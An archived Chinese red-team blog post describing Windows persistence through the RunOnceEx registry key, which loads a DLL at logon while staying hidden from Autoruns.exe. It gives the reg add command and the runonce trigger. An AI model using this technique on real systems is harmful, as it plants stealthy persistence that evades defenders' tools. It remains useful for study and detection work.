---
title: RunOnceEx
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/RunOnceEx.html
published_at: '2018-03-22'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
summary: 1.发现一种技术来执行DLL文件，而不会在登录时被autoruns.exe检测到。 需要管理员权限，不属于userland。 运行这个漏洞 2.mbox.dll将在下次登录时启动。或者你可以运行这个命令来触发执行： 链接(link)：<https://oddvar.moe/2018/03/21/persistence-...
license: 版权归原作者所有
content_hash: sha256:ba5719496fd50a494be7a50076ccf93a841b338831fed2400a9c3b6f0f744098
---

> **原文标题**：RunOnceEx
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/RunOnceEx.html>
> **发布日期**：2018-03-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/111B9E88668CCEEF802CA5E4F80BEF12.jpg)

## 视频演示：

## 使用RunOnceEx进行持久化 - 隐藏自Autoruns.exe

1.发现一种技术来执行DLL文件，而不会在登录时被autoruns.exe检测到。
 需要管理员权限，不属于userland。

运行这个漏洞

```stylus
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx\0001\Depend /v 1 /d "C:\Users\demon\mbox.dll"
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1521729671229.jpg)

2.mbox.dll将在下次登录时启动。或者你可以运行这个命令来触发执行：

```stylus
runonce /Explorer
```

链接(link)：<https://oddvar.moe/2018/03/21/persistence-using-runonceex-hidden-from-autoruns-exe/>
<https://support.microsoft.com/en-us/help/310593/description-of-the-runonceex-registry-key>
